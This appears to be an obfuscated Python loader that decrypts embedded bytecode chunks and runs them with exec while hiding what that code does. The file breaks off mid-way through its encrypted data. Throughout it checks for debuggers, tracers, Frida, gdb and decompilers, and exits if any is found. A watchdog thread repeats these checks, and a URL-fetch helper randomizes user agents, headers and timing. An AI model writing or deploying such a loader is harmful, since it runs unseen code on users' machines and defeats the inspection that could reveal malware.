import os as _os,sys as _sys,base64 as _b64,subprocess as _sp
import hashlib as _hl,hmac as _hm,lzma as _lx,gc as _gc
import builtins as _bi,random as _rd,struct as _st
def _rawpayload58(_h,_c,_k):
 _e=bytes.fromhex(_h)
 return bytes(_a^_b for _a,_b in zip(_e,(_k*(len(_e)//len(_k)+1))[:len(_e)])).decode()
def _cryptonaut43(_h):return _rawpayload58(_h,"rt",_pk_rt)
def _vaultshift63(_h):return _rawpayload58(_h,"sec",_pk_sec)
def _goodjobs66(_h):return _rawpayload58(_h,"sys",_pk_sys)
_pk_rt=_pk_sec=_pk_sys=b"\x00"*16
not any(_v in _sys.version for _v in ['3.12', '3.13', '3.14']) and (print('Python version tidak cocok, install 3.12 / 3.13 / 3.14'),_sys.exit(1))
_msalt=bytes.fromhex('38678a3aeea954e2192a963a7e76fce44f306fd03f7d07fe0f4b7fca21af7934')
class _LicMgr:
 def __init__(self,k,v):self.key=k;self._v=v;self._tok=None
 def _hash(self):
  import hashlib
  return hashlib.sha256((self.key+self._v).encode()).hexdigest()
 def issue(self):self._tok=self._hash()[:16];return self
 def validate(self):return bool(self._tok) and len(self._tok)==16
class _LicValidator:
 def __init__(self,m):self._m=m
 def run(self):return self._m.issue().validate()
_lic_sys=_LicValidator(_LicMgr(__import__("platform").node(),"prot_v2"))
_lic_ok=_lic_sys.run()
class _TokCache:
 _store={}
 @classmethod
 def set(cls,k,v,ttl=3600):
  import time;cls._store[k]=(v,time.time()+ttl)
 @classmethod
 def get(cls,k):
  import time;e=cls._store.get(k)
  if e and time.time()<e[1]:return e[0]
  cls._store.pop(k,None);return None
_TokCache.set("sess",__import__("hashlib").md5(str(_lic_ok).encode()).hexdigest(),7200)
_sess_ok=_TokCache.get("sess") is not None
class _CfgLoader:
 _d={"mode":"secure","level":3,"retry":2}
 def __init__(self):self._c=dict(self._d)
 def get(self,k,d=None):return self._c.get(k,d)
 def merge(self,u):self._c.update({k:v for k,v in u.items() if k in self._d})
 def fp(self):
  import hashlib,json
  return hashlib.sha256(json.dumps(self._c,sort_keys=True).encode()).hexdigest()[:8]
_cfg=_CfgLoader()
_cfg.merge({"level":3 if _lic_ok else 1})
_cfg_fp=_cfg.fp()
class _RateLimit:
 _hits={}
 @classmethod
 def check(cls,k,limit=5,window=60):
  import time;_n=time.time();_h=cls._hits.get(k,[])
  _h=[_t for _t in _h if _n-_t<window];_h.append(_n);cls._hits[k]=_h
  return len(_h)<=limit
_rl_ok=_RateLimit.check("auth") and _lic_ok
def _hexdrifter94(_k,_l):
 _o=bytearray()
 _c=0
 while len(_o)<_l:
  _o+=_hl.sha256(_k+_st.pack(">Q",_c)).digest()
  _c+=1
 return bytes(_o[:_l])
def _voidwalker50(_d,_k,_n,_mk,_sid):
 _ek=_hl.sha256(_k+_n+_sid).digest()
 _exp=_hm.new(_k,_sid+_n+_d,_hl.sha256).digest()
 _macok=_exp==bytes.fromhex(_mk)
 if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a60e06d8072f5f4472c3c7683d12400'), _sid, "OK" if _macok else "FAIL")
 if not _macok:
  if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a60e06d8072f5ce45372d31bcf9135b4d05d154a85bf5e04a24293aeeb82a7b7d05cf51b442b4f3482b617aeef40e5b5308c651a642f5e34e243a37aaf1145304'), _sid)
  _sys.exit(4)
 _ks=bytearray(_hexdrifter94(_ek,len(_d)))
 _dec=bytearray(_a^_b for _a,_b in zip(_d,_ks))
 try:
  import ctypes as _cw
  _cw.memset((_cw.c_char*len(_ks)).from_buffer(_ks),0,len(_ks))
 except:
  for _p in [0xFF,0x00,0xAA]:
   for _i in range(len(_ks)):_ks[_i]=_p
 del _ks,_ek,_exp;_gc.collect()
 return bytes(_dec)
def _deepvault77():
 _o=bytearray()
 _o+=_b64.b64decode('tbGy6wyADdY=')
 _o+=bytes.fromhex('631d47091f6c6a2b')
 _o+=_b64.b85decode('>(Erkg0<x5')
 _o+=bytes.fromhex('249a07b9a5f1fb99')
 return bytes(_o)
_mauapacil49=[bytes.fromhex(_s) for _s in ['e4bc7f8ec17b72a485994121477ba602019d08a6c0fbfdd24e1f9ee2a53b2136','1c58c3cda5daccbe2e0048a05d4c1c285eb76f46bae572977e7704160e06ef77']]
_stg_lbl=['s1', 's0']
_cipherwall93=bytearray(_deepvault77())
_byteflux88=bytes(_cipherwall93)
for _ki,_ks in enumerate(_mauapacil49):
 _byteflux88=_hm.new(_byteflux88,_ks+_stg_lbl[_ki].encode(),_hl.sha256).digest()
_cipherwall93=bytearray(_byteflux88)
del _byteflux88
_pk_rt =_hm.new(bytes(_cipherwall93),b"pool_rt", _hl.sha256).digest()[:16]
_pk_sec=_hm.new(bytes(_cipherwall93),b"pool_sec",_hl.sha256).digest()[:16]
_pk_sys=_hm.new(bytes(_cipherwall93),b"pool_sys",_hl.sha256).digest()[:16]
_khok=_hm.new(bytes(_cipherwall93),bytes(_cipherwall93),_hl.sha256).hexdigest()=='db4e4b457e5ae1d895fe0e13070ef8701fc076ba38ebcf7bd3e953ed1a8e482c'
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a60e06d8072f5ec4e3a2b3eaff9091a4840d051a156ef'), "OK" if _khok else "FAIL")
not _khok and (print("[ ERROR ] Verifikasi build gagal (key mismatch)."),_sys.exit(3))
_nggaktembus16=bytearray(_hm.new(bytes(_cipherwall93),b"build_key",_hl.sha256).digest())
if _os.environ.get("OBF_DEBUG", "0") == "1":
 import faulthandler as _fh; _fh.enable()
 print("="*55)
 print(_cryptonaut43('617a60e06d8072f5c869051d058dd133756c05d40fe91ff565abd7681287d120747176f671840f98c86f06'))
 print(_cryptonaut43('617a60e06d8072f5e14a362422a6f1095e5240d018a644a1ee4d63aad65ab0145f5943c34dab5bf5e640222676baf515174a57c35ba2'))
 print("="*55)
 import platform as _plat
 print(_cryptonaut43('617a60e06d8072f5d752372039a0aa'), _sys.version.split()[0])
 print(_cryptonaut43('617a60e06d8072f5d747223c30a1e20a00'), _plat.machine(), _plat.system())
 print(_cryptonaut43('617a60e06d8072f5c65920206c'), _plat.architecture()[0])
 print("="*55)
 print(_cryptonaut43('617a67e565e774e4a8121e681586d524716e6aeb769315f5ce46332724bab0411a4840d04bae40bba7482b2d35a5b085baaa05ed73'))
_naonbang35=[]
def _nulldrift32():
 global _naonbang35
 import builtins as _bx,types as _tx
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _orig = _bx.__dict__.get("exec")
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e253262b76bae9175f04'), type(_orig))
 _ok = isinstance(_orig,_tx.BuiltinFunctionType)
 _naonbang35.append("EXECOK" if _ok else "EXECBAD")
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e253262b6c'), "OK" if _ok else "FAIL (diam-diam direkam)")
def _nullsector73():
 global _naonbang35
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _trace_ok = True
 try:
  _trace = _sys.gettrace()
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e04e373c24aff30200'), _trace)
  _trace_ok = _trace is None
 except Exception as _e:
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e04e373c24aff3021a7b7de17d977b9cc86579'), _e)
  _trace_ok = False
 _naonbang35.append("TRACEOK" if _trace_ok else "TRACEBAD")
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e04e373c24aff30200'), "OK" if _trace_ok else "FAIL (diam-diam direkam)")
 _bm=["pydevd","debugpy","bdb","pdb","rpdb","thxyzz404","pycdc","decompyle3","uncompyle6"]
 _mod_ok = True
 try:
  _found = [m for m in _bm if m in _sys.modules]
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5ea44273d3aabe35d'), _found if _found else "OK")
  _mod_ok = not _found
 except Exception as _e:
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5ea44273d3aabe3477f6666e76893669ac911'), _e)
  _mod_ok = False
 _naonbang35.append("MODOK" if _mod_ok else "MODBAD")
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5ea44273d3aabe35d'), "OK" if _mod_ok else "FAIL (diam-diam direkam)")
 if _DEBUG and "EXECOK" not in _naonbang35: print(_cryptonaut43('617a60e06d8072f5ee45372d31bcf913431e649818816e9ccb0b6b2c3faffd4a5e5744cf18a346a7e24022257f'))
def _nullweave23():
 global _naonbang35
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _req_ok = True
 try:
  import requests as _rq,types as _tq,inspect as _ins
  _m=_rq.sessions.Session.request
  if isinstance(_m,_tq.FunctionType):
   _s=_ins.getfile(_m);_rf=_ins.getfile(_rq.sessions.Session)
   _req_ok = (_s==_rf)
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5f54e323d33bde41400'), "OK" if _req_ok else "FAIL (diam-diam direkam)")
 except Exception as _e:
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5f54e323d33bde4141a7b7de17d977b9cc86579'), _e)
  _req_ok = False
 _naonbang35.append("REQOK" if _req_ok else "REQBAD")
 _http_ok = True
 try:
  import urllib.request as _uq,http.client as _hcq,types as _tq2,inspect as _ins2
  for _fn,_owner,_label in ((_uq.urlopen,_uq,"urllib.urlopen"),(_hcq.HTTPConnection.request,_hcq.HTTPConnection,"http.client"),(_hcq.HTTPSConnection.request,_hcq.HTTPSConnection,"https.client")):
   if isinstance(_fn,_tq2.FunctionType):
    _s2=_ins2.getfile(_fn);_of=_ins2.getfile(_owner)
    if _s2!=_of:
     _http_ok = False
     if _DEBUG: print(_cryptonaut43('617a60e06d8072f5ef442c2376baf5155e5b51c753b446f5f74a27296c'), _label)
  if _DEBUG and _http_ok: print(_cryptonaut43('617a60e06d8072f5f2592f243facbf0f4e4a558c5bab46b0e95f79681985'))
 except Exception as _e:
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5f2592f243facbf0f4e4a558c5bab46b0e95f630d0e8dd5376e776aec02'), _e)
  _http_ok = False
 _naonbang35.append("HTTPOK" if _http_ok else "HTTPBAD")
 if _DEBUG and ("TRACEOK" not in _naonbang35 or "MODOK" not in _naonbang35): print(_cryptonaut43('617a60e06d8072f5ee45372d31bcf913431e679818816e9ccb0b6b2c3faffd4a5e5744cf18a346a7e24022257f'))
_sigmalayer86=_hl.sha256(__import__("json").dumps([[str(x) for x in _nulldrift32.__code__.co_consts],list(_nulldrift32.__code__.co_names),list(_nulldrift32.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
_nullgate64=_hl.sha256(__import__("json").dumps([[str(x) for x in _nullsector73.__code__.co_consts],list(_nullsector73.__code__.co_names),list(_nullsector73.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
_bitreaper68=_hl.sha256(__import__("json").dumps([[str(x) for x in _nullweave23.__code__.co_consts],list(_nullweave23.__code__.co_names),list(_nullweave23.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e7a8121e681586d524716e6aeb769315f5d45f312138a9b017555149821ee746bbf34e243a3fbae947595640c153b40fb1e24d2a2633aab085baaa05ed73'))
def _kagakbisa23(_bk):
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 try:
  _naonbang35.append(_sigmalayer86)
  _naonbang35.append(_nullgate64)
  _naonbang35.append(_bitreaper68)
 except Exception:
  _naonbang35.append("SELFHASH_ERR")
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e443262b3da7fe001a574bd65da05dbcf352632f24afe00f14100b'))
 _fps = bytes.fromhex('9a7ec308d228380771857c1042543318')
 _fpb = "|".join(_naonbang35).encode()
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e1422d2f33bce0155350518210b34aa7ea4a303d3deee302565808ca59b447fcbd'), _fpb[:60])
 if _DEBUG and _fpb != b'EXECOK|TRACEOK|MODOK|REQOK|HTTPOK|30f66ebe27f346dc4607ac9096a4ddc44e8fff144b52e25dd564d86796f66e72|8251e902154dd78941a1ffd4137c12c00c77b1f78d5ab0c2569acc786d1e2044|87989359286dae520c30d4adcca76f69575ac863770388ad3da843cb4eb4da6c': print(_cryptonaut43('617a60e06d8072f5e1422d2f33bce01553505182758e7c98c67f000076e3ae475f5843c75bb346a3e20b282d2feef10c5b5005d159ab4ebdab0b272d35a1e9475b5544cc18a346a5e6402221'))
 _proof = _hm.new(_fps, _fpb, _hl.sha256).digest()
 _ebk = _hm.new(bytes(_bk), _proof, _hl.sha256).digest()
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e24d252d35baf9115f1e4ec741e74bb0f542352d32eeb80a4f5042c951a90fb7e245223a7aeefd1254594ecb56e75bbce34a2861'))
 return bytearray(_ebk)
def _santuyy16(_obj,_ns):
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c253262b23baf9095d1e55c341ab40b4e3056d66'))
 try:
  if _DEBUG:
   print(_cryptonaut43('617a60e06d8072f5d844212276bae9175f04'), type(_obj))
   print(_cryptonaut43('617a60e06d8072f5d844212276aaf91500'), [x for x in dir(_obj) if not x.startswith("_")][:10])
   print(_cryptonaut43('617a60e06d8072f5d84421227891cf04565f56d1679815'), _obj.__class__)
   _ccn=_vaultshift63('5f918ec7ced432275f')
   if hasattr(_obj, _ccn):
    print(_cryptonaut43('617a60e06d8072f5e4441c2b39a0e3134904'), getattr(_obj,_ccn))
    print(_cryptonaut43('617a60e06d8072f5e4441c2637a3f51400'), _obj.co_names)
    print(_cryptonaut43('617a60e06d8072f5e4441c2e3fa2f5095b534098'), _obj.co_filename)
    print(_cryptonaut43('617a60e06d8072f5e4441c2637a3f55d'), _obj.co_name)
    print(_cryptonaut43('617a60e06d8072f5e4441c2b39aaf547525b5d98'), _obj.co_code.hex()[:100])
  _ns.setdefault("__builtins__", __import__("builtins"))
  _ns.setdefault("__name__", "__main__")
  _ns.setdefault("__file__", __file__)
  exec(_obj, _ns)
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e253262b6ceedf2c'))
  _sys.stdout.flush()
  import sys
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5f45f272723bab001564b56ca5da3'))
 except Exception as _e:
  if _DEBUG: print(_cryptonaut43('617a60e06d8072f5e253262b768bc8247f6e71eb778915'), _e)
  import traceback; traceback.print_exc()
  _sys.exit(2)
 try: del _obj,_ns
 except: pass
 _gc.collect()
def _phantomkey48():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _results = []
 _clean = True
 try:
  _trace = _sys.gettrace()
  if _DEBUG: _results.append((_cryptonaut43('7d7b71f66a866c90bd'), _trace))
  if _trace is not None:
   if _DEBUG: _results.append((_cryptonaut43('7d7b71f66a866c90bd'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_cryptonaut43('7d7b71f66a866c90a76e1b0b139ec42e75701f'), _e))
  _clean = False
 try:
  _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
  _tracerpid = 0
  for _ln in _r.stdout.splitlines():
   if _vaultshift63('688cb0c7c4c8113a48') in _ln:
    _tracerpid = int(_ln.split(":")[-1].strip())
    break
  if _DEBUG: _results.append((_cryptonaut43('6e6c64e17d957f9cc311'), _tracerpid))
  if _tracerpid != 0:
   if _DEBUG: _results.append((_cryptonaut43('6e6c64e17d957f9cc311'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_cryptonaut43('6e6c64e17d957f9cc30b0610158bc03373716b98'), _e))
 try:
  _r=_sp.run(["cat","/proc/self/maps"],capture_output=True,text=True,timeout=2)
  _bad=["frida","gdb","lldb","r2pipe","radare","pydevd","debugpy"]
  _found = [b for b in _bad if b in _r.stdout.lower()]
  if _DEBUG: _results.append((_cryptonaut43('777f75f102'), _found if _found else "OK"))
  if _found:
   if _DEBUG: _results.append((_cryptonaut43('777f75f102'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_cryptonaut43('777f75f118827796c27b17011980aa'), _e))
 try:
  _found = False
  for _fd in _os.listdir("/proc/self/fd"):
   try:
    _link = _os.readlink(f"/proc/self/fd/{_fd}")
    if _vaultshift63('5a8cb8c0c0') in _link.lower():
     _found = True; break
   except: pass
  if _DEBUG: _results.append((_cryptonaut43('7c7a1f'), "FOUND" if _found else "OK"))
  if _found:
   if _DEBUG: _results.append((_cryptonaut43('7c7a1f'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_cryptonaut43('7c7a05e760846a85d3620c066c'), _e))
 if _DEBUG:
  print("="*55)
  print(_cryptonaut43('617a60e06d8072f5c66517017b8ad5256f7905f06d897b9cca6e631a139dc52b6e6d1f'))
  for _rl,_rv in _results: print(f"  ", _rl, _rv)
  print("="*55)
 return _clean
def _bangkocak26():
 import time as _tm,threading as _th,builtins as _bx,types as _tx
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 while True:
  try:
   _tm.sleep(_rd.uniform(2,5))
   try:
    if _sys.gettrace() is not None:
     if _DEBUG: print(_cryptonaut43('617a60e06d80728eca640d010281c23a1a5940d64cb54eb6e20b05091f82bc474e5b57cf51a94ea1ee4524'))
     _os._exit(7)
   except Exception: pass
   try:
    _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
    for _ln in _r.stdout.splitlines():
     if _vaultshift63('688cb0c7c4c8113a48') in _ln and int(_ln.split(":")[-1].strip())!=0:
      if _DEBUG: print(_cryptonaut43('617a60e06d80728eca640d010281c23a1a6a57c35ba25d85ee4f630e1787dc4b1a4a40d055ae41b4f3422d2f'))
      _os._exit(7)
   except Exception: pass
   try:
    _bm=["pydevd","debugpy","bdb","pdb","rpdb","frida","thxyzz404"]
    if any(_m in _sys.modules for _m in _bm):
     if _DEBUG: print(_cryptonaut43('617a60e06d80728eca640d010281c23a1a534ac64dab4af5c16a0a047aeee40248534ccc59b346bbe0'))
     _os._exit(7)
   except Exception: pass
   try:
    if not isinstance(_bx.__dict__.get("exec"),_tx.BuiltinFunctionType):
     if _DEBUG: print(_cryptonaut43('617a60e06d80728eca640d010281c23a1a5b5dc75be747bae840630e1787dc4b1a4a40d055ae41b4f3422d2f'))
     _os._exit(7)
   except Exception: pass
   if _DEBUG: print(_cryptonaut43('617a60e06d80728eca640d010281c23a1a4a4cc153e7609e'))
  except SystemExit: raise
  except Exception: pass
def _gilabener72(_t):
 import time as _tm
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 while True:
  _tm.sleep(_rd.uniform(3,6))
  if not _t.is_alive():
   if _DEBUG: print(_cryptonaut43('617a60e06d80728ed06a170b1e8adf20671e48cd56ae5bbaf50b372024abf1031a5344d651eb0fa1e2592e2138afe40e5459'))
   _os._exit(7)
def _coreblind30():
 import threading as _th
 _t1=_th.Thread(target=_bangkocak26,daemon=True); _t1.start()
 _t2=_th.Thread(target=_gilabener72,args=(_t1,),daemon=True); _t2.start()
def _shadowexec63(_b):
 try:
  import ctypes as _cw
  _cw.memset((_cw.c_char*len(_b)).from_buffer(_b),0,len(_b))
 except:pass
 for _p in [0xFF,0x00,0xAA,0x55,0x00]:
  for _i in range(len(_b)):_b[_i]=_p
 _gc.collect()
def _ngapainbro76(_url):
 import urllib.request as _ur,ssl as _sl,random as _rr,time as _tm
 _ctx=_sl.create_default_context()
 _ctx.verify_mode=_sl.CERT_REQUIRED
 _ctx.check_hostname=True
 try:_ctx.minimum_version=_sl.TLSVersion.TLSv1_2
 except:pass
 try:_ctx.set_ciphers("ECDH+AESGCM:ECDH+CHACHA20:DHE+AESGCM:!aNULL:!eNULL:!MD5:!RC4")
 except:pass
 _uas=['Mozilla/5.0 (Linux; Android 12; POCOPHONE F1) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/124.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 14; Redmi Note 13) AppleWebKit/537.36 Chrome/123.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 Chrome/122.0.0.0 Mobile Safari/537.36']
 _ua=_rr.choice(_uas)
 _jit=_rr.uniform(0.2,1.5);_tm.sleep(_jit)
 _hdrs=[("User-Agent",_ua),("Accept","text/plain,*/*;q=0.9"),
  ("Accept-Language","id-ID,id;q=0.9"),("Connection","keep-alive"),("Cache-Control","no-cache")]
 _rr.shuffle(_hdrs)
 _req=_ur.Request(_url)
 for _hn,_hv in _hdrs:_req.add_header(_hn,_hv)
 try:
  with _ur.urlopen(_req,context=_ctx,timeout=15) as _resp:return _resp.read()
 except Exception:return None
def _encrypted92(_d,_p):
 _t=_d[_p];_p+=1
 if _t==0:return None,_p
 if _t==1:return True,_p
 if _t==2:return False,_p
 if _t==3:return _st.unpack_from(">q",_d,_p)[0],_p+8
 if _t==4:return _st.unpack_from(">d",_d,_p)[0],_p+8
 if _t==5:
  r,i=_st.unpack_from(">dd",_d,_p);return complex(r,i),_p+16
 if _t==6:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  return _d[_p:_p+_n].decode(),_p+_n
 if _t==7:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  return bytes(_d[_p:_p+_n]),_p+_n
 if _t==8:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _it=[]
  for _ in range(_n):
   _v,_p=_encrypted92(_d,_p);_it.append(_v)
  return tuple(_it),_p
 if _t==9:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _it=[]
  for _ in range(_n):
   _v,_p=_encrypted92(_d,_p);_it.append(_v)
  return frozenset(_it),_p
 if _t==10:
  _co,_p=_corephantom91(_d,_p);return _co,_p
 if _t==11:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _sid=_d[_p:_p+_n].decode();_p+=_n
  return _ghostmode37(_sid),_p
 return None,_p
def _dstr(_d,_p):
 _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
 return _d[_p:_p+_n].decode(),_p+_n
def _dstup(_d,_p):
 _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _it=[]
 for _ in range(_n):
  _s,_p=_dstr(_d,_p);_it.append(_s)
 return tuple(_it),_p
def _corephantom91(_d,_p):
 import types as _tp
 _ac,_pc,_kc,_nl,_ss,_fl,_fl1=_st.unpack_from(">iiiiiii",_d,_p);_p+=28
 _cn=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _cs=bytes(_d[_p:_p+_cn]);_p+=_cn
 _ln=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _lt=bytes(_d[_p:_p+_ln]);_p+=_ln
 _en=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _et=bytes(_d[_p:_p+_en]);_p+=_en
 _nm,_p=_dstup(_d,_p)
 _vn,_p=_dstup(_d,_p)
 _fv,_p=_dstup(_d,_p)
 _cv,_p=_dstup(_d,_p)
 _fn,_p=_dstr(_d,_p)
 _na,_p=_dstr(_d,_p)
 _qn,_p=_dstr(_d,_p)
 _nco=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _co_list=[]
 for _ in range(_nco):
  _v,_p=_encrypted92(_d,_p);_co_list.append(_v)
 try:
  def _tmpl(): pass
  _kw=dict(co_argcount=_ac,co_posonlyargcount=_pc,co_kwonlyargcount=_kc,
   co_nlocals=_nl,co_stacksize=_ss,co_flags=_fl,co_firstlineno=_fl1,
   co_consts=tuple(_co_list),co_names=_nm,co_varnames=_vn,
   co_freevars=_fv,co_cellvars=_cv,co_filename=_fn,co_name=_na)
  try: _kw["co_qualname"]=_qn
  except: pass
  try: _kw["co_linetable"]=_lt
  except: pass
  try: _kw["co_exceptiontable"]=_et
  except: pass
  try: _kw["co_code"]=_cs
  except: pass
  _obj=_tmpl.__code__.replace(**_kw)
 except Exception:
  _obj=_tp.CodeType(_ac,_pc,_kc,_nl,_ss,_fl,_cs,tuple(_co_list),_nm,_vn,_fn,_na,_qn,_fl1,_lt,_et,_fv,_cv)
 _co_list.clear();del _co_list,_cs,_lt,_et;_gc.collect()
 return _obj,_p
def _ghostmode37(_sid):
 _sl_db={'b20b97b167e0888f': {'chunks': ['SnPeQXu&02R<IM)`AFt}fK^pF05od*6d&(_?^`;6*uQ)v&_b`)WYm47F>*5@!~6=CKtqEFI>', 'W(>`&#X_)O=IKqLfbKF4-4~<f!9}{{DuBq)3)nc>@Y*wtkP(q-udsLn36;5K@>$*dWEM2dUO', 'A97V!VVyJ|dW4FB=0h%cp*coay1po;QL=s)K!G!UksQXS23MT&9tbwriG?<6M#IVI)`guvK5', 'k8k*nhFyikJR1PI<{*{A0R0oOzH1~SFFT&pAi$o;N|^*x&WWH;xD1#xsF+(1*1w4Lbf26(9V', 'VIAq9TtEN9va*FsVGZG2ZV!EC9<Zumn<p3Vv!Jm1uqrb7aZ5*GdXH6#if#)S2zkcHs{>oJjY', 'QiB{r-AB<rW}k;mPWvl%lKmIY-{}H6OnqQN@fQb?xCyKeR#Lfl-0C+Ychqwtx@($$ICf3pxB', '33-%icX7;Z;9kKZYS~(UAQni&8sngG2=Y2!%*0#)i?~hVH!}duaiE3FRGj$8ezPDEr(S3%`p', 'TW;HSFwo{BjQ@$MvhUgiM)e)Pm^ubuh_n+cHLH<#=LeGMHDGlBU{mmh+Nf-BP$5HmHo=yRVm', '<6Ew0-|&L5oLexwVsKZ-w|HV-Y?55zoG-srtR`zdUwTrhp?FI?tFeM;i9>lxUJCW'], 'nonce': '802a0b86dc2b6d2c553f7e80e90e98c5', 'mac': '09994c182570a973c2abe3611057acac478c9e6d297c72bcb853140f6fb46383', 'salt': '035b3d76eaaf90314583fbf5e13d1cd6', 'parent': '8d51b5fb24c459d8', 'nested': []}, 'b4fc670bd8426bc7': {'chunks': ['yG`phTmIgKNln8)6VMRzu|$ITU|(k9Bh!-8>lJ`)b~9~P_L*r*KF=Sg{oq!t2Jd^vF;r48CY', 'KC|tu`gYN<!y~H+6B1OWR5=8ry|9<Sz3T7<|GOCgwaD4Bsz&rTrpB9uAZ?x-s-mS&Bf}sV_A', 'I4XzF;rPA4l)iC1vZ!ul>vW-A+Zi|^$01c9ZnF>AUsBkuU^Ysy5pbtmkzoMP#n3Uwzj<18Gb', '|IqzZ56|p_}uYArd=pRzlP_ykaC<R$?KJgH`qOKpWCBy)i@pIGg&MM7M|26G<p;TIX0|R&z(', '8}zYk1&?HLDxw<NTqa1J~j7xUv5!iJrfyJUR(z}w6x6N7tzyau6dcTs?2_HU+oZR-_J@G;bf', ')EM7(d1YCJTY{bcX;j82w~he3613-80$u`*m0>PO%!o@Zy+}7;mJe4IK~Mc%pHqr@cZ8rus6', '4V}Q7yIE^xx}x7TKd=(&7zm;BoZlr1Bep9E_?jGp4O_EC2<UH-KoBE|DIApYLG{EU6UJG+|z', 'jQp%D}S9d&ry*%Y4HUY=9!QvOfQz1+%#h_ZK?`ZoqN`WXcVr+;}4jK2&RNgb!E)SJvj;47CU', '0HeOqILX-#T+_C3r`BmFoMeu1RdXlYf!!BtGGmel~km&O#8q%++&G2)O3Y6FbW?9#gHBCBZ~', 'ER+--iqB|<~^kwmnTG0NaSG&QD!ae#t7fR)ej6=mmb6V*q<RlBU?iV}P^aN{mli$G!&H>l#d', 'DWL5m<u^?m>8^JO{;7DKwAbe1Y(+Xu!dUmEkGNCqKu&-G?dvqN*e8TD9APz>)M-=)K((q*z-', 'pk#>A`$0;zE20-U1;wA{BysHymuoH=bC>KnL2W)v#BaX2Rba;r6#f&Tx6Tm@{Qbm}#YJz_U;', '?LIZ`b>Jo8KO=0)izV<8;%Z*^>UJZ$msv0fKme^VX>W;`nQ6s|#mG`|B%`SG6>#FrzWw^eDc', 'yRbqr~Nf|N?wG*l;PpNF?}H5gd^6BOR*W63vFhg73Yj^nO#G}0d~$o2UMK8?19ex!c_LhRpu', 'Z>=L2${yA$vmpTob9WPL>>Xv6TXVSfVggIFcf_W3JAsYEXF$*E7ira>A#+}iuS`l5hi$)cb%', 'CeuKC!z|(GaMCKh908@yH^oxc;O7hC)>rnUR)Z|R%=VRo@uCgJj*{$55(z45cvMAP-kU?6ci', 'J!6Ug^n`mi<icDq9E+r##z47jif22*W8<y^NR8n83jF<a_J%QBnOtJ+hKzijbvkV-WV-wQ)C', 'xO`|;tw+~6v!g%TS&?q76T%+e`mad38IF=sh@ihK}E~HY|HbBd+&1I-M9V)Hogy@l%er!=y&', 'SIKy2%^M#>j`^<Nzvp-rYuM6Ash}+*ZNReUEYl}@$mqR_i-d$E7eL;{+smTw~wk585XivmHK', '(%eyKQr7{(uTIcCqESvHVEl6nWe6U&(hvfpLWaDHG@Y6>ib*ef?20_&tUiJlFg^R{47g!0Uy', '-rwt4JrMyNuR^=`B1#WU5UWAid!6txC2dE(E$I%5WqG}sBC#mA!BL<3jk*7HCh9F(!{{^u!T', 'vO|1LKM+k7l)fBviF3vosV&!|M}hY@NbYB|lele=B20-6B)2A8-hNUKZkgt%HVyeYa#1pmHL', 'SW}f$H)B2ghq^{d_1WVW6PJy15;S|q&dzw~ZoXeH>W5H>jXpP0JA^1(z#7TCghog(o`a-O=H', '%w1mfb{rFC332%rO{z(9aTl9vpPLl%YC0l-s`fm9c3~Kof`c6>PRU&%1)QX$W``kVgtc<9@r', '_&KOJ}fip`a{`3;0q`Zx5tbb4<kng@4ho#`O6fI`&=ITTnt{r=9Y8=91(^&}VGG<xh_3`Q>>', 